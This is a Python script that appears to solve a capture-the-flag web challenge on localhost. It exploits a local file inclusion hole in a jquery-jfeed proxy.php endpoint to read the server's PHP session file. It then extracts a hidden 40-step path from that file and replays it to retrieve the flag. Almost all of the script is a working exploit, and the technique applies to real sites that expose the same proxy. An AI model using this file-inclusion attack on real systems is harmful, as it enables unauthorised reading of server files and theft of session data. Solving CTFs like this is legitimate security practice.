import requests
import re
import sys

URL = "http://localhost:6969"

def main():
    s = requests.Session()
    s.get(f"{URL}/?act=respawn")
    phpsessid = s.cookies.get("PHPSESSID")
    print(f"Session ID: {phpsessid}")
    lfi_url = f"{URL}/javascript/jquery-jfeed/proxy.php"
    lfi_payload = f"/tmp/sess_{phpsessid}"
    r = s.get(lfi_url, params={"url": lfi_payload})
    
    if "path|a:40" not in r.text:
        print(f"Response error: {r.text}")
        return

    try:
        raw_data = r.text.split('path|')[1]
        all_ints = re.findall(r'i:(\d+);', raw_data)
        path = [int(x) for x in all_ints[1::2]][:40]
    except Exception as e:
        print(f"Error: {e}")
        return

    for step, side in enumerate(path):
        resp = s.get(f"{URL}/?act=move&step={step}&side={side}")
        if "dead" in resp.text:
            print(f"Dead at step {step}.")
            return 
        if step == 39:
            print("Done!")
            if "|" in resp.text:
                flag = resp.text.split("|")[1]
                print(f"FLAG: {flag}")
            else:
                print("No flag found!")

if __name__ == "__main__":
    main()